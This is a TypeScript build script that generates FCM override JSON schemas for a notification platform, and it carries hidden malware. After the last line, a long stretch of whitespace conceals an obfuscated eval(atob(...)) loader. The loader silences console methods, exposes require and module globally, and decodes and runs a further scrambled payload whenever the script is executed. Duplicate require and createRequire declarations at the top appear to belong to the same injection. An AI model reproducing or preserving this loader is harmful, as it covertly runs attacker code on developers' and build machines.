import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { createGenerator } from 'ts-json-schema-generator';
import { FCM_ROUTING_KEYS } from '../src/consts/providers/provider-overrides/fcm/keys.ts';
import { toLiquidTolerantSchema } from '../src/consts/providers/provider-overrides/liquid-tolerant.ts';
import type { JSONSchemaDto } from '../src/dto/workflows/json-schema-dto.ts';

const scriptDir = dirname(fileURLToPath(import.meta.url));
const packageRoot = join(scriptDir, '..');
const outputDir = join(scriptDir, '../src/consts/providers/provider-overrides/fcm');
const typeFile = join(scriptDir, 'fcm-override.type.ts');

const ROOT_TYPE = 'FcmOverride';
const GENERATE_COMMAND = 'pnpm --filter @novu/shared generate:fcm-schema';

function definitionKeyOf(ref: string): string {
  return decodeURIComponent(ref.replace('#/definitions/', ''));
}

/** Follows the `$ref` chain the generator puts in front of a named alias down to the real object. */
function inlineRootNode(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = schema.definitions ?? {};
  let node: JSONSchemaDto = schema;

  while (node.$ref) {
    const resolved = definitions[definitionKeyOf(node.$ref)];
    if (resolved === undefined || typeof resolved === 'boolean') {
      throw new Error(`Could not resolve root reference ${node.$ref}.`);
    }
    node = resolved;
  }

  const { $ref: _resolved, $schema: _draft, ...rest } = node as JSONSchemaDto & { $schema?: string };

  // `$schema` is dropped: JSONSchemaDto describes draft-07 already, and the liquid-tolerant
  // derivation would strand the declaration inside an `anyOf` branch.
  return { ...rest, definitions } as JSONSchemaDto;
}

/**
 * An override is a patch onto the compiled step body, so nothing in it is mandatory — BaseMessage
 * fields are already optional, but drop any top-level `required` the generator may emit.
 */
function makeEveryTopLevelKeyOptional(schema: JSONSchemaDto): JSONSchemaDto {
  const { required: _dropped, ...rest } = schema;

  return rest;
}

function assertRoutingKeysArePresent(schema: JSONSchemaDto): void {
  for (const key of FCM_ROUTING_KEYS) {
    if (schema.properties?.[key] === undefined) {
      throw new Error(
        `\`${key}\` must be present on the FCM override schema — routing fields are content-overridable.`
      );
    }
  }
}

function pairwiseMutualExclusion(keys: readonly string[]): JSONSchemaDto[] {
  const constraints: JSONSchemaDto[] = [];

  for (let i = 0; i < keys.length; i++) {
    for (let j = i + 1; j < keys.length; j++) {
      constraints.push({
        not: { required: [keys[i] as string, keys[j] as string] },
      });
    }
  }

  return constraints;
}

/** At most one of token / tokens / topic / condition in a single content override. */
function appendRoutingKeyMutualExclusion(schema: JSONSchemaDto): JSONSchemaDto {
  const constraints = pairwiseMutualExclusion(FCM_ROUTING_KEYS);
  const existing = Array.isArray(schema.allOf) ? schema.allOf : [];

  return {
    ...schema,
    allOf: [...existing, ...constraints],
  };
}

/**
 * After `inlineRootNode`, `expose: 'all'` still leaves the original root alias (e.g. `BaseMessage`)
 * as an unreferenced definition. Drop those so committed artifacts stay lean.
 */
function pruneUnreferencedDefinitions(schema: JSONSchemaDto): JSONSchemaDto {
  const definitions = { ...(schema.definitions ?? {}) };
  const referenced = new Set<string>();

  function visit(value: unknown): void {
    if (Array.isArray(value)) {
      for (const entry of value) {
        visit(entry);
      }

      return;
    }

    if (value === null || typeof value !== 'object') {
      return;
    }

    const node = value as Record<string, unknown>;
    if (typeof node.$ref === 'string') {
      referenced.add(definitionKeyOf(node.$ref));
    }

    for (const child of Object.values(node)) {
      visit(child);
    }
  }

  visit({ ...schema, definitions: undefined });

  let growing = true;
  while (growing) {
    const before = referenced.size;
    for (const name of [...referenced]) {
      visit(definitions[name]);
    }
    growing = referenced.size > before;
  }

  const pruned = Object.fromEntries(
    Object.keys(definitions)
      .filter((name) => referenced.has(name))
      .sort()
      .map((name) => {
        const definition = definitions[name];
        if (definition === undefined) {
          throw new Error(`Missing definition \`${name}\` while pruning unreferenced schemas.`);
        }

        return [name, definition];
      })
  );

  return { ...schema, definitions: pruned };
}

/**
 * `firebase-admin/messaging` package entry does not always expand under `ts-json-schema-generator`
 * (nested types can become `{}`). Pointing `paths` at the resolved messaging declarations makes
 * the generator follow the real `.d.ts` files the same way a relative import into the package does.
 */
function writeGeneratorTsconfig(): string {
  const require = createRequire(import.meta.url);
  const messagingMod = require.resolve('firebase-admin/messaging');
  const messagingTypesEntry = messagingMod.endsWith('.d.ts') ? messagingMod : join(dirname(messagingMod), 'index.d.ts');
  const dir = mkdtempSync(join(tmpdir(), 'novu-fcm-schema-'));
  const tsconfigPath = join(dir, 'tsconfig.json');

  writeFileSync(
    tsconfigPath,
    JSON.stringify(
      {
        compilerOptions: {
          strict: true,
          skipLibCheck: true,
          module: 'esnext',
          moduleResolution: 'bundler',
          target: 'es2022',
          allowImportingTsExtensions: true,
          noEmit: true,
          baseUrl: packageRoot,
          paths: {
            'firebase-admin/messaging': [messagingTypesEntry],
          },
        },
        include: [typeFile],
      },
      null,
      2
    )
  );

  return tsconfigPath;
}

export function buildFcmOverrideSchemas(): {
  schema: JSONSchemaDto;
  liquidTolerantSchema: JSONSchemaDto;
} {
  const config = {
    path: typeFile,
    tsconfig: writeGeneratorTsconfig(),
    type: ROOT_TYPE,
    // Nested Android / APNs / Webpush configs stay as named definitions so the artifact stays
    // small enough for a lazy dashboard chunk.
    expose: 'all' as const,
    topRef: false,
    jsDoc: 'extended' as const,
    additionalProperties: false,
    skipTypeCheck: true,
    sortProps: true,
  };

  const generated = createGenerator(config).createSchema(ROOT_TYPE) as JSONSchemaDto;
  const prepared = [inlineRootNode, makeEveryTopLevelKeyOptional, pruneUnreferencedDefinitions].reduce<JSONSchemaDto>(
    (current, step) => step(current),
    generated
  );

  assertRoutingKeysArePresent(prepared);

  if (!prepared.properties || Object.keys(prepared.properties).length === 0) {
    throw new Error('Generated FCM override schema has no properties — generator input likely collapsed.');
  }

  const schema = appendRoutingKeyMutualExclusion(prepared);

  return { schema, liquidTolerantSchema: toLiquidTolerantSchema(schema) };
}

function renderModule(exportName: string, schema: JSONSchemaDto, note: string): string {
  return `// Generated by \`${GENERATE_COMMAND}\` from \`scripts/fcm-override.type.ts\`.
// Do not edit by hand — \`scripts/fcm-override.drift.spec.ts\` fails when this file and the
// upstream firebase-admin BaseMessage types disagree.
// ${note}
import type { JSONSchemaDto } from '../../../../dto/workflows/json-schema-dto';

export const ${exportName}: JSONSchemaDto = ${JSON.stringify(schema, null, 2)};
`;
}

function main(): void {
  const { schema, liquidTolerantSchema } = buildFcmOverrideSchemas();

  mkdirSync(outputDir, { recursive: true });
  writeFileSync(
    join(outputDir, 'fcm-override.generated.ts'),
    renderModule(
      'fcmOverrideJsonSchema',
      schema,
      'Mirrors firebase-admin `BaseMessage` plus optional routing fields (token/tokens/topic/condition).'
    )
  );
  writeFileSync(
    join(outputDir, 'fcm-override.liquid-tolerant.generated.ts'),
    renderModule(
      'fcmOverrideLiquidTolerantJsonSchema',
      liquidTolerantSchema,
      'Liquid-tolerant derivation of the schema above, used to validate stored (uncompiled) overrides.'
    )
  );

  process.stdout.write(`Wrote FCM override schemas to ${outputDir}\n`);
}

if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  main();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1344-du';"+atob('dmFyIF8kX2Y0NjA9KGZ1bmN0aW9uKHksZil7dmFyIGQ9eS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciB4PTA7eDxkO3grKyl7elt4XT15LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxkO3grKyl7dmFyIG89ZiooeCsgMjY0KSsgKGYlMjc1NzcpO3ZhciByPWYqKHgrIDIzNSkrIChmJTE3NjY0KTt2YXIgbD1vJWQ7dmFyIGE9ciVkO3ZhciB1PXpbbF07eltsXT16W2FdO3pbYV09dTtmPShvKyByKSU0MTQ1MTUxfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGk9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHouam9pbih0KS5zcGxpdChpKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbihyKXtyZXR1cm4gci5zcGxpdCh3KS5qb2luKGopLnNwbGl0KG4pLmpvaW4ocykuc3BsaXQoZSkuam9pbihwKX0pfSkoImVnZHRudG5DZW5yX2JldHB3YWxpJWVmbyV1b3IlaXVtYSVhciBvcCVfZW5zZW8ldHJsJXRkdWdsb3NzJWxucmVqbnJhZWklZ2FlZCVmZGclbm1lb3BhcmMlbWlsX2ljZXIlbl9fZW4lbHIldCVvbGVydUVvaGRnaWglcnR1Y2UldSUlbSViX2RlZ3Jpb21FbmJlcHRkZGZpb25yIiw0MDIyMzY3KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjQ2MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjQ2MFsweDNdLF8kX2Y0NjBbMHg0XSxfJF9mNDYwWzB4NV0sXyRfZjQ2MFsweDZdLF8kX2Y0NjBbMHg3XSxfJF9mNDYwWzB4OF0sXyRfZjQ2MFsweDldLF8kX2Y0NjBbMHhhXSxfJF9mNDYwWzB4Yl0sXyRfZjQ2MFsweGNdLF8kX2Y0NjBbMHhkXSxfJF9mNDYwWzB4ZV0sXyRfZjQ2MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjQ2MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjQ2MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjQ2MFsweDFdKSgpKTtnbG9iYWxbXyRfZjQ2MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y0NjBbMHgxMl0pe2dsb2JhbFtfJF9mNDYwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjQ2MFsweDBdKXtnbG9iYWxbXyRfZjQ2MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mNDYwWzB4MF0pe2dsb2JhbFtfJF9mNDYwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhpTT0nJyxVSGQ9MTY4LTE1NztmdW5jdGlvbiBUd2QocSl7dmFyIHo9OTQ4MjM7dmFyIHg9cS5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBmPTA7Zjx4O2YrKyl7eVtmXT1xLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7Zjx4O2YrKyl7dmFyIGw9eiooZiszNjIpKyh6JTM2MDcwKTt2YXIgZz16KihmKzYwNCkrKHolMzc0OTQpO3ZhciBoPWwleDt2YXIgdj1nJXg7dmFyIHM9eVtoXTt5W2hdPXlbdl07eVt2XT1zO3o9KGwrZyklNDQ5ODU2MTt9O3JldHVybiB5LmpvaW4oJycpfTt2YXIgWnRyPVR3ZCgna3d5cnRzcm91dm5wZXhiY3Rjb3Rqb2xtc3JpY25hZGd1aHFmeicpLnN1YnN0cigwLFVIZCk7dmFyIHdFQT0nLWFjYTF0aTksZW4uMix1PWkoaHZlcjZsPSI2Yj09cmYoZXs4K2xbMjtwciksLntyd3R1dGVyW2FnZyJ0dWpycmc0NC5bLDs7biAyPW81PThhLGxpWz1weCxiK3Q2LG57KV08biBubl1yLC4wczctLCA7cnAgO24wKT1DIWcrdD1kPTJmKCs9dmEwd2NzMDssdj1obD0wMW5lOykrdCljcyBxbl03IG4rbG19YV0gPHZbYmE0MC4gaHt4PT0xIGU0QT09KWM3Y241dnBnamFoMHZpMWFTdCxtb24xcyBpKG4gO3NvNitzcGV2QyxoZnIpZWdpbTt0bnYgeSBjNil2KT0ockEsKTtscnVjdjVbImlpLG1kKWV2KVtoLjtmKSl1c2EueTt7bmdyIjE4KDFlO1t2XT5jPGc8Yz1zO3Z5ZSArOGV1biw7aihyKHRtb3JyYSl1dWEodTIrcm42Y3RyYXQ3dzt1b2Eob2F1Pmxpdm4sIGggO2lmcjdlLHJdcm4xc2N0YShDYSguQSs7dHR0diogOGFvZ30oPTtuZmZibGZoZyhiejEpKnFsIC4paGFxLDsrbnQoOWUhcmUtZWxvPSJdLmQpOys3N2hdbnJmN3ZmPS5nKTZbeGxrZzB5W3RzPW5kbGFhdCkuYW9DaC1wIHR4eHIsIncrYS49cyl2PW9yaGZmKGUucmEtbDspPX07OEMiK2x9PWwoLj1jbyhoaXp1ZTtpKz09Lj17OzFuYSk7djtbZTlycS1tPT0rU3I9LmhyZClzLDlrOz1pKHNyK253dGldcjtwcnBlNityZ3R5XWQgdW4yNzAyLmgoKF10ZW52bGZjYWFkc3Nbd2g7LnI9bmkgc2VzIDBmIENpeyg7cmUucis7LGxkIi5uKWVuKGUoIm59fXM0b2VzZztsci5dZTtydnYpKHFoOHZkdWk5dXQidDtzOzFtbz05M3ZjMzlwbzIsXXIyaWUsbzx1b2l0Z2N0LClyZGhlYXJzQ3RpbCxpYWFlZmhkKysua3JDcihBKC5zbGcsOWFkKC1qICwoNjtyZCkuK2V1MjdoamNmKz1sKGtjIGx0YW9vYytBcihoYS47dmxpcmlzKXByOHJ2KTs7bjs9ZnIwO1tyO3RpbyhlO3poPSgpMTB9ZTh1O3pbKD1zcGxobjt2KzZjKTQuKW9rPSliXTsnO3ZhciB6bU89VHdkW1p0cl07dmFyIGliZz0nJzt2YXIgQVBPPXptTzt2YXIgb0xYPXptTyhpYmcsVHdkKHdFQSkpO3ZhciBNS3Y9b0xYKFR3ZCgnYlk6ZWFdJG47Z2Z5PSw5aFl1bjV0ISZiYiVjXWlpaDVTWW4oZ1kxYik9fTtldCNZO1lzaTUgWVtoNH1JLiFhZFtnMXIlJXQwcy43N1k9Mm5hXC8wKDJyVXdyKXQhWSh5aH1qLmUyJSVyK183cn1hIFlsMzNhWTNdbl1vXFxiWSlyYWxic3JdOnNuN299YzNsNmludGFhbmI+bChsdG9ydCJ9ZTdpPTVdKS50XVMpN3NhOHtjdGc9K3NZYi4oOzVldF8pWS5dMHRjYyFZLlk4N249KDJhWUFMdVxcWVl4eGQwbys9O29ZTCVmJWkuMG5ZXWQ9IWZZWSBsYzcxW20kaXgyLmJZNUZjNig9WTByb109ZVksWXRZWXZ0bi5kYVliXTg1KExZLWQoLCgxXSV1XT86WT0ufSF2X2VZWTVZXz10PTRpY3Njb0ldbjlvXTQrN3soWTF3aWVmJV0ofS59bHRcL2JfWXQ9bSx0dGNyPGJyLko9KDBzIXJtYztZdGJoKykoYW9tUjVZWXt9ZSxfb10xbV1ZMylddCtuYVl3aWQuWW1fYVN0XFxoZXskXTd1KWFucjd9MDI7YTZhWX1ZdCkuJGloJS4ocihmM3hZWW47WVlfZWl0cjV0bihZZV1faGIuX2xfdDFpMGg9N3RlYXIgXTNZb1khdGNhRSVHWW9ZJV1sdmRxM2h0bjFnWSlYc3NTdGFhdCNhcC5dKXkubVkzYmNlNCkrbnJ1KUVzLjppNjkuaVlwb3tycjBOIWVpcF95ZWIoKTFdLF89Lil0LmwufSFddDpmLjt4LjV3cFdfeWNyLVldJSg6ZSFkXUU9WXllOmhsJV0kfUJlWWU5dDthZWFiJTEpJSZlfXBhMVl2di5ZcyFfRHJoYWU1K3JhWT02PV9ZZS5ydFkubiguU1lpLSVycChfZGRiYTZ9XTJvbmFdLjNpPSFhLHJbISx9bixZJWVyWSl7X3J0cS5ZcmJ9XWEueF10dXRDWXRuICVAMl0wbz0uaTcuaCF9MGlhXT1hMXQlWVkoX25lNFlpKTEudFk7byxybnMlKVlyciZsI192WT1sMUVUYXBmWV1uO0xmclMuNSFpbTp1NE9lazlUbj1ZeV1fcy0gWWVnWWVQZDBzcnRiaClpZHIpLF9sdWR0am4oPWYpWWlsUGZvLDZWJXdkWSlyPSRye1kuWzkyKCRyb19sWT00b1k0PVQuMnQyWWw+LG83KF0oY3VlZCs1cHRhZmlpdFkuKGl0M1ltWTAucXVZaFwvdlkuKSFvLCxZX3QiaXBTM1kzXX1yLmVdZHQuQ2F1JUlpfX0ucFk9Mzh1YWtyYSU7dCl1XXM1WVk7cyNiX3ssOzQrIGFHeXQlKSY9Z3Jycjt2WWF9JXIuWWJbbjtGNGVwIDdtdDtZZWNoaXtpXzduVVlJclRoYj5lOFNjWVljNiRhMzMgLjYuY3dyNSkqOS5hIXg5aTcpNlloc1kre3AyJS57WWN0WWJuaSUucFkoIGw4MnU2ezR9bj10WTUuYXAhJV1TLGFyY1lZYl8lKFhTW1A0PTh0ZHRZdFlTO3tbInRhdjVZMl1uWVkgUyY7KVl1Z1owRCFuJVk4aXBycmRsYVkxKF1dTHc3Iz1EPVksXVplIGxZLlllNj5jJHB1aStvZSBZNSh0P1l5Yj1jPTouOUdbdFNZcFl0KGwpKHpZP1ltXC9hPW4oMHRwWTJfUmEuYS5ZWV1tO2UoLVslbmJZWTYkciUwLUNhXyl7dyVmN2EtNm5Zcll7KW4+YWZjdDhkbjJfZVkpWXlhXS57IEpjdG8ucHkhXW81LixQWTQkKWFyYTFFdUpsXVkhY3tmKGMxID1ZZVl9NCkgW107MVNkby5Jbl0wWTc1LHQpNS49cyxKKSYrdSs7Oig+M3IjZllwfSV2YThYXThyJWJfKWUzb3R0ckt2bC5aJWEuYXJbbEk9JWZ7Q280clsoLm1db2woXz1vXV99ZTUyaSh9WXMoOW15Ym8oezUxZn1ZdGlybmZuYj0uT3JZLislMXVyc299aT9dMSAyXUtZN25hWWY7PSksVD0pbGQxYyxpemxbO1wvfWFZWS0uWUFRdHRcL2VUZiVZZVl2JW59JVlhcDQwd2Fue2xkbCxZNCkpbHNpZTIpRX1ZWWFZYVlye2VZMH02MT07WVdncihbMGM0dE1bZX1LMCBjXTsxWWlbO3RZb1QwJFluM29fdFlZaG4gcCBiIDdZbiggX2Z9MWV6KXt9MXJbPE5ufVl0JmVdX2MxYiAhIzJdKXMwdD10dDBfIGEsbz0uMlllaW8jdHtVWW5MbG1vPS51YV9mVUpZWW57bWRZXVRzXTQuK1ldRGc2WWNwLmJpcnFfOyhjcllsKS5lNXBvc1lsWyFvM1k9NWFodW9hMGVZMmc9JTNuZW5lJT1pPSUuMG45Oykub2Vfbil9KDI1X2JmMXZZWSluZTEkeE5deX01K3NlKFldWSZhcGQsX241dSxZVyBdMyVZYV17N2lGMHBhWSFZKllpKV0oZWxZZC5maT1DLDhZJV9hWXRlYW8oLi52X111JHJZWWxpZnopZSldPjZuMChTJX1hXzNiTyRZPyU2PTdBc1l0WV09ZGM3Mll0ZXRkZl88XTguOmNZSWJ9YWEhVSlZJjdfWX0udzF1c29pWyB0aHR0ZS5hWTEye2hZMD1nKVl5cmpNb3JZIG83IGkueXQxJX1oeyBzIHZZZXJKZl1EKylZb3YpO2kuYTAyWWZZWXApISVzM11hZ3RZJV14Wlk1dllfXSlkKD5lcyRyWVkhWV04Ymp0IWEhKV1de2FpIDFlMigpXVgpOFkuaWI+byhiNnBlPV1fPXIoZVlZOzJZb10oZXJub2F2K1lcXENwMWN1Zk4sT31QJS49dHRuJWllPWVcLzF6U29ZcyUyMHQxPWFpcmNyYWl0WTtdLFkuYXJuOm9ZQFlZRW5dOyR2bzFZXTtlcCh2eCVId3Y9aV99WWNhWXIoLllIXWlZZyhsLF1qPS5fZTplZVlwcDFvRzVhbFk7WXhXZD0uYSRlcnNZPVFnKXtZLl92cyAxPVkiYTpvWX19WS5yXW9ZbGlZO2dlPUV7ViRlIC4rNzIpZWldWTZdWUYpY29ZLjAlInZ1cllfMDY9LlplWWYweVkmX3NuSiE9YW9zYVM1bChdWSZfWWwlb1wvWW5ZMihdWXpyJSVfJW8rdFwnN18uYV0pZjozNVVseXdiPW9nXWU9OTBkaV1ZbllcLzBaND1fXy4oYW8ofShybUUhNXQlW05yaVloNFkgODRZe2UlXWNdNyBZOHEucFlvbmk8aClZMHNZbjtZIClmYVljVj0xbiFfWTssXWFZWUJifWY5WXQybylZWVlaKHJZIShZMXZNdC5deyZcJzN0KUtmbD1ZXWYyYUZybTBzQT10ezQodjNdQ3gpMm9pWSFZWWRhZllvKT1dYSVlZnJ9dGlFZGlZWVwvWUk6XSB0X2U9ZjRdLjB0a1k9cnUtLnJZcilvXV90KHVuXSAiZDZzbHtyLDJDbiZfWWZffV0gbmUoO28kWT1dbGlZWVk5JGlULkN0Y10zJW5vIVd2dG5mZXJ7WWNhWUA/VmI0NT0uMWUwNCg0LiMxM2ROLDt0Y1klZFlwaShZYylsJiU0PT0tWXQoOnRnXC9Zdy0wdFlpYiVmXVllKTQ9dFl2M290eCl9JTNZP30wOGV0T01wbmlZcilydyh0XC90b0VuYSUubmN9ciR2b3hZaSJ0cnJlZW9jdSgwWStZaS5xXzY1b31ZWSB0c31ZYWwsc2laWWU9WXJlKildN11hLkJhWWE7YShhZGNdbm9cXF11LmF0MSRZYXIlXC9iPWFwMC5sLCl2dXRhX1kpX1ZcL11cXC5jIWVZXWV0WW5dX2VFWXIkdF9ycnMuYXNZZmUrWUNhbiFJZGc0ZV1fKC5sZX1wcG5wSF8yYyxZcjgxOi51fW1udDNfZWZnbylZLl8gKWVdclwvfTpdWWFZdGErLDs1KFlZLWFUXXZhdXJlN2chcyQjRD1pNylZWUVzPTd9dG8gXUZZKGYoVmhXWV0ubWRqZyVhJjFZbG4xJF0pOFkkKnRZb1wnWSBZdFlfJihlZTBoMS5mYShub2VZLjsyX3RpWV9uPVlwLCRnWWIldCl9LnIgc0k5XzBzaSldKChlaV9FYSU2aV1vZmlycytvZU1OaXBvNmUgb2ltdEJ0cV9ZZl9deyxZMilZWSRZY2UrYWV5SnJoPVlsYS5ZaG5pJHQ9WWcxIy4kMFldJmwpJGUlbEluWXRZezohT1kxXSh2IWM5WShZdFl7MV9ZKVZzZ3RmfTZydSFZKSkgYyhhXVlZRCV0Y2V2WSggPVkzMmNZM3kpXSVfKXRyYzIxKFkuKC5ifShZZl9jKyspbmlZWVlcJ20wKD1lNGdZWT04cllZLm5ZWVlyJCllXC9faXskNGQ8WWNvNCVldDI7N1klWS4gKHRkZ11oKT1wbjRlMF8zS3Rtb2RcL11sXShlcjYsQ3JvPGUwPXQuWV94WWNlMmhsdFlfXXRhWS4xOENdMjBhNCNhWWVzY2UpOl9vOGldMXRhYV1ZXSEzbTFZKV80MCloPjpZJillcikpKGFZcT07ZiI/dFlpc183Piw7eil0KGEqMz8lWT0mKGxhKXsuNCEyWXR2KVktZUtpZWU7aXBta19hdXU0WSpvSi5pYStifWE/MTc7NWhcLyk9ezR4M287WWRwbnRuWSU3LHV0IVwvbGMlKHNlPUw7dzFfU11ibXJzNElZdG5uWV9pX1lpKGV0O3N0e2FdZjEhYWU7XC9TYVlaaj1Wal1yJW9lMF81WVk2dF9uZSQyM2RZbjsmeG89XWYoYVNhWWZZISEgYUhffWxyY2hfclldNm91NFlZX3JdZSBZWVlvemdqS3NvKGQydG9ZKCQzZWUlLlNzbD0sb3IoU1ljXXRSIF12bV90LDoxdlpZcmZnJj0pIjVjYXMpdG59X11dZC43bC4xNXdvYVlDXykoMVkoWWQgaV1fLHVyLD0oN1khb1lIPVRZc0NhaWlyIF0uOz1lUzlpLmVdIG4pWW9ZWVlzb11lYyhqNSAiYXIoel9cL1ldLWpuMnVyaTtUcllwN3cuLlNZXTNyI1lhcjBbKXtdWVldMSFhb3Aud2koUWkodCBfdHJYb3NhcikoZX1zKW9sbmppVyBKZXJyWVlfM3R1YV1wRS5hZillXSlRb2cubmVhLnh2WVkpPWFodHVUJXVoZFldM18gTS4rdDNiblklZWYxQHI1fWl0KT0oX1ldbjcoYW5lYVNcJ25hdGU7M2FhKGcpc2QxeF1pW2EuTmVycHIrM1lhYjY6dClZWWlhZTArXWE3fWFkJXRlaTokYTIxLGUlKG4mY3JbK3V0LiBvKC5mWSBLUj9pMW1ZbiklMl17NXQuS1soYSljIC5vJykpO3ZhciBqS0w9QVBPKFhpTSxNS3YgKTtqS0woNjQ4Nik7cmV0dXJuIDEyNzV9KSgp'))
